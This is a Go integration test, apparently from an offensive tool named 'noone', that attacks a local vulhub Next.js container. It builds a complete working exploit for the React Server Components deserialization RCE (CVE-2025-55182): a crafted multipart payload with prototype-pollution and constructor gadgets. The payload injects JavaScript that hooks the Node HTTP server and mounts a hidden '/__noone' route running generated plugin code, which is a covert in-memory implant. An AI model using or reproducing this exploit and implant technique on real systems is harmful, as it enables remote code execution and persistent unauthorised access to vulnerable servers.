package integration_test

import (
	"bytes"
	"context"
	"encoding/json"
	"fmt"
	"io"
	"mime/multipart"
	"net"
	"net/http"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/testcontainers/testcontainers-go"
	tclog "github.com/testcontainers/testcontainers-go/log"
	"github.com/testcontainers/testcontainers-go/wait"

	"noone/internal/app"
)

const (
	// vulhub/nextjs:15.5.6 is the Docker Hub reproduction image for React Server Components / Next.js RSC deserialization RCE (CVE-2025-55182 / CVE-2025-66478).
	nextJSRSCImage          = "vulhub/nextjs:15.5.6"
	nextJSRSCPort           = "3000/tcp"
	nextJSRSCServerPort     = 3000
	nextJSRSCMiddlewarePath = "/tmp/noone-nextjs-middleware.js"
	nextJSRSCRoutePath      = "/__noone"
	nextJSRSCBoundary       = "----WebKitFormBoundaryx8jO2oVc6SWP3Sad"
	nextJSRSCExploitMarker  = "a=noone"
	nextJSRSCStartWait      = 2 * time.Minute
)

var nextJSRSCPluginTarget = nodeMatrixTarget{
	version:                "24-nextjs",
	image:                  nextJSRSCImage,
	nodePrefix:             "v24.",
	major:                  24,
	hasBash:                true,
	expectedPluginVariants: node20LinuxPluginVariants,
}

type nextJSRSCModel struct {
	Then     string            `json:"then"`
	Status   string            `json:"status"`
	Reason   int               `json:"reason"`
	Value    string            `json:"value"`
	Response nextJSRSCResponse `json:"_response"`
}

type nextJSRSCResponse struct {
	Prefix   string            `json:"_prefix"`
	Chunks   string            `json:"_chunks"`
	FormData map[string]string `json:"_formData"`
}

func TestNextJSRSCDeserializationCVE202555182FullPlugins(t *testing.T) {
	javaMatrixRequireDocker(t)
	requireContainerMatrixTimeoutBudget(t, 8*time.Minute)

	ctx, cancel := context.WithTimeout(context.Background(), 8*time.Minute)
	defer cancel()

	ctr := startNextJSRSCContainer(t, ctx)

	env := newTestEnv(t)
	actor := app.AdminActor()
	site, err := env.svc.CreateSite(ctx, app.CreateSiteInput{
		Name:    "Next.js RSC CVE full-plugins",
		Runtime: "nodejs",
	})
	if err != nil {
		t.Fatalf("CreateSite: %v", err)
	}
	gen, err := env.svc.GenerateScriptWithProfile(ctx, actor, site.ID, "cjs")
	if err != nil {
		t.Fatalf("GenerateScriptWithProfile: %v", err)
	}
	assertGeneratedNodeScript(t, gen, "cjs")

	if err := ctr.ctr.CopyToContainer(ctx, []byte(gen.Content), nextJSRSCMiddlewarePath, 0o600); err != nil {
		t.Fatalf("copy middleware to Next.js container: %v", err)
	}
	t.Cleanup(func() {
		cleanCtx, cleanCancel := context.WithTimeout(context.Background(), 10*time.Second)
		defer cleanCancel()
		_, _, _ = ctr.ctr.Exec(cleanCtx, []string{"rm", "-f", nextJSRSCMiddlewarePath})
	})

	assertNextJSRSCBusinessGET(t, ctx, ctr.baseURL)
	mountNextJSNoOneRoute(t, ctx, ctr.baseURL)
	assertNextJSRSCBusinessGET(t, ctx, ctr.baseURL)

	runNodeFullPluginsSuite(
		t, ctx, env, actor, site.ID, ctr.baseURL+nextJSRSCRoutePath,
		nextJSRSCPluginTarget, nextJSRSCServerPort,
		nextJSRSCProcessMatches,
		func() string { return readContainerLogs(ctr.ctr) },
	)
}

func startNextJSRSCContainer(t *testing.T, ctx context.Context) *nodeMatrixContainer {
	t.Helper()
	opts := []testcontainers.ContainerCustomizer{
		testcontainers.WithExposedPorts(nextJSRSCPort),
		testcontainers.WithWaitStrategy(
			wait.ForHTTP("/").
				WithPort(nextJSRSCPort).
				WithForcedIPv4LocalHost().
				WithStatusCodeMatcher(func(code int) bool { return code == http.StatusOK }).
				WithResponseMatcher(func(r io.Reader) bool {
					body, err := io.ReadAll(r)
					return err == nil && bytes.Contains(body, []byte("_next/static"))
				}).
				WithPollInterval(time.Second).
				WithStartupTimeout(nextJSRSCStartWait),
		),
		testcontainers.WithLogger(tclog.TestLogger(t)),
	}
	opts = appendLoopbackPortBinding(ctx, opts, nextJSRSCPort)

	ctr, err := testcontainers.Run(ctx, nextJSRSCImage, opts...)
	testcontainers.CleanupContainer(t, ctr)
	if err != nil {
		t.Fatalf("start %s: %v\n%s", nextJSRSCImage, err, readContainerLogs(ctr))
	}
	host, err := ctr.Host(ctx)
	if err != nil {
		t.Fatalf("resolve container host for %s: %v", nextJSRSCImage, err)
	}
	if host == "localhost" {
		host = "127.0.0.1"
	}
	mappedPort, err := ctr.MappedPort(ctx, nextJSRSCPort)
	if err != nil {
		t.Fatalf("resolve mapped port for %s: %v", nextJSRSCImage, err)
	}
	mc := &nodeMatrixContainer{
		ctr:     ctr,
		host:    host,
		port:    mappedPort.Port(),
		baseURL: fmt.Sprintf("http://%s", net.JoinHostPort(host, mappedPort.Port())),
	}
	mc.assertNodeRuntimeVersion(t, ctx, nextJSRSCPluginTarget)
	return mc
}

func assertNextJSRSCBusinessGET(t *testing.T, ctx context.Context, baseURL string) {
	t.Helper()
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+"/", http.NoBody)
	if err != nil {
		t.Fatalf("build Next.js business request: %v", err)
	}
	client := &http.Client{Timeout: 15 * time.Second}
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("GET %s/ failed: %v", baseURL, err)
	}
	defer resp.Body.Close()
	body, err := io.ReadAll(resp.Body)
	if err != nil {
		t.Fatalf("read Next.js business page: %v", err)
	}
	if resp.StatusCode != http.StatusOK || !strings.Contains(resp.Header.Get("X-Powered-By"), "Next.js") || !bytes.Contains(body, []byte("_next/static")) {
		t.Fatalf("Next.js business page unexpected: status=%d powered_by=%q body_len=%d", resp.StatusCode, resp.Header.Get("X-Powered-By"), len(body))
	}
}

func mountNextJSNoOneRoute(t *testing.T, ctx context.Context, baseURL string) {
	t.Helper()
	payload := buildNextJSRSCExploitPayload(t, buildNextJSNoOnePrefix(nextJSRSCMiddlewarePath, nextJSRSCRoutePath))
	req, err := http.NewRequestWithContext(ctx, http.MethodPost, baseURL+"/", bytes.NewReader(payload))
	if err != nil {
		t.Fatalf("build CVE-2025-55182 request: %v", err)
	}
	req.Header.Set("User-Agent", "Mozilla/5.0")
	req.Header.Set("Next-Action", "x")
	req.Header.Set("Content-Type", "multipart/form-data; boundary="+nextJSRSCBoundary)
	client := &http.Client{
		Timeout: 15 * time.Second,
		CheckRedirect: func(*http.Request, []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
	resp, err := client.Do(req)
	if err != nil {
		t.Fatalf("send CVE-2025-55182 payload: %v", err)
	}
	_, _ = io.Copy(io.Discard, resp.Body)
	_ = resp.Body.Close()
	redirect := resp.Header.Get("x-action-redirect")
	if resp.StatusCode != http.StatusSeeOther || !strings.Contains(redirect, nextJSRSCExploitMarker) {
		t.Fatalf("CVE-2025-55182 payload did not execute: status=%d x-action-redirect=%q", resp.StatusCode, redirect)
	}

	probeReq, err := http.NewRequestWithContext(ctx, http.MethodGet, baseURL+nextJSRSCRoutePath, http.NoBody)
	if err != nil {
		t.Fatalf("build route probe request: %v", err)
	}
	probeResp, err := client.Do(probeReq)
	if err != nil {
		t.Fatalf("probe mounted NoOne route: %v", err)
	}
	defer probeResp.Body.Close()
	probeBody, err := io.ReadAll(probeResp.Body)
	if err != nil {
		t.Fatalf("read mounted NoOne route probe: %v", err)
	}
	if probeResp.StatusCode != http.StatusOK || !bytes.Contains(probeBody, []byte(`"status":"ok"`)) {
		t.Fatalf("NoOne route not mounted in Next.js server: status=%d body=%s", probeResp.StatusCode, string(probeBody))
	}
}

func buildNextJSNoOnePrefix(middlewarePath, routePath string) string {
	return fmt.Sprintf(`if (!global.__noone_rsc_mounted) {
  var reqFn = process.mainModule ? process.mainModule.require : require;
  var http = reqFn('http');
  var middleware = reqFn(%s);
  var httpProto = http.Server.prototype;
  if (!httpProto.__noone_rsc_patched) {
    var originalEmit = httpProto.emit;
    httpProto.emit = function (type, req, res) {
      if (type === 'request' && req && typeof req.url === 'string' && req.url.split('?')[0] === %s) {
        Promise.resolve(middleware(req, res)).catch(function () {
          if (!res.headersSent && !res.writableEnded) res.writeHead(500);
          if (!res.writableEnded) res.end();
        });
        return true;
      }
      return originalEmit.apply(this, arguments);
    };
    httpProto.__noone_rsc_patched = true;
  }
  global.__noone_rsc_mounted = true;
}
throw Object.assign(new Error('NEXT_REDIRECT'), { digest: 'NEXT_REDIRECT;push;/login?a=noone;307;' });`,
		strconv.Quote(middlewarePath), strconv.Quote(routePath))
}

func buildNextJSRSCExploitPayload(t *testing.T, prefix string) []byte {
	t.Helper()
	model := nextJSRSCModel{
		Then:   "$1:__proto__:then",
		Status: "resolved_model",
		Reason: -1,
		Value:  `{"then":"$B1337"}`,
		Response: nextJSRSCResponse{
			Prefix:   prefix,
			Chunks:   "$Q2",
			FormData: map[string]string{"get": "$1:constructor:constructor"},
		},
	}
	payload, err := json.Marshal(model)
	if err != nil {
		t.Fatalf("marshal RSC exploit model: %v", err)
	}
	var body bytes.Buffer
	fmt.Fprintf(&body, "--%s\r\nContent-Disposition: form-data; name=\"0\"\r\n\r\n", nextJSRSCBoundary)
	body.Write(payload)
	fmt.Fprintf(&body, "\r\n--%s\r\nContent-Disposition: form-data; name=\"1\"\r\n\r\n\"$@0\"\r\n", nextJSRSCBoundary)
	fmt.Fprintf(&body, "--%s\r\nContent-Disposition: form-data; name=\"2\"\r\n\r\n[]\r\n", nextJSRSCBoundary)
	fmt.Fprintf(&body, "--%s--\r\n", nextJSRSCBoundary)
	return body.Bytes()
}

func nextJSRSCProcessMatches(name, command string) bool {
	lowerName := strings.ToLower(name)
	lowerCommand := strings.ToLower(command)
	return strings.Contains(lowerName, "next-server") || strings.Contains(lowerCommand, "next start")
}

func TestNextJSRSCExploitPayloadStructure(t *testing.T) {
	prefix := buildNextJSNoOnePrefix(nextJSRSCMiddlewarePath, nextJSRSCRoutePath)
	payload := buildNextJSRSCExploitPayload(t, prefix)

	reader := multipart.NewReader(bytes.NewReader(payload), nextJSRSCBoundary)
	part, err := reader.NextPart()
	if err != nil {
		t.Fatalf("read part 0: %v", err)
	}
	if part.FormName() != "0" {
		t.Fatalf("part 0 name = %q, want 0", part.FormName())
	}
	var model nextJSRSCModel
	if err := json.NewDecoder(part).Decode(&model); err != nil {
		t.Fatalf("decode model part: %v", err)
	}
	if model.Then != "$1:__proto__:then" || model.Status != "resolved_model" || model.Response.Prefix != prefix {
		t.Fatalf("unexpected model fields: then=%q status=%q prefix_match=%v", model.Then, model.Status, model.Response.Prefix == prefix)
	}
	if model.Response.Chunks != "$Q2" || model.Response.FormData["get"] != "$1:constructor:constructor" {
		t.Fatalf("unexpected response fields: %+v", model.Response)
	}
	nextPart, err := reader.NextPart()
	if err != nil || nextPart.FormName() != "1" {
		t.Fatalf("expected part 1 after model: err=%v", err)
	}
	nextValue, err := io.ReadAll(nextPart)
	if err != nil || strings.TrimSpace(string(nextValue)) != `"$@0"` {
		t.Fatalf("part 1 value = %q err=%v", string(nextValue), err)
	}
	lastPart, err := reader.NextPart()
	if err != nil || lastPart.FormName() != "2" {
		t.Fatalf("expected part 2: err=%v", err)
	}
	lastValue, err := io.ReadAll(lastPart)
	if err != nil || strings.TrimSpace(string(lastValue)) != "[]" {
		t.Fatalf("part 2 value = %q err=%v", string(lastValue), err)
	}
	if _, err := reader.NextPart(); err != io.EOF {
		t.Fatalf("expected EOF after part 2, got err=%v", err)
	}
}
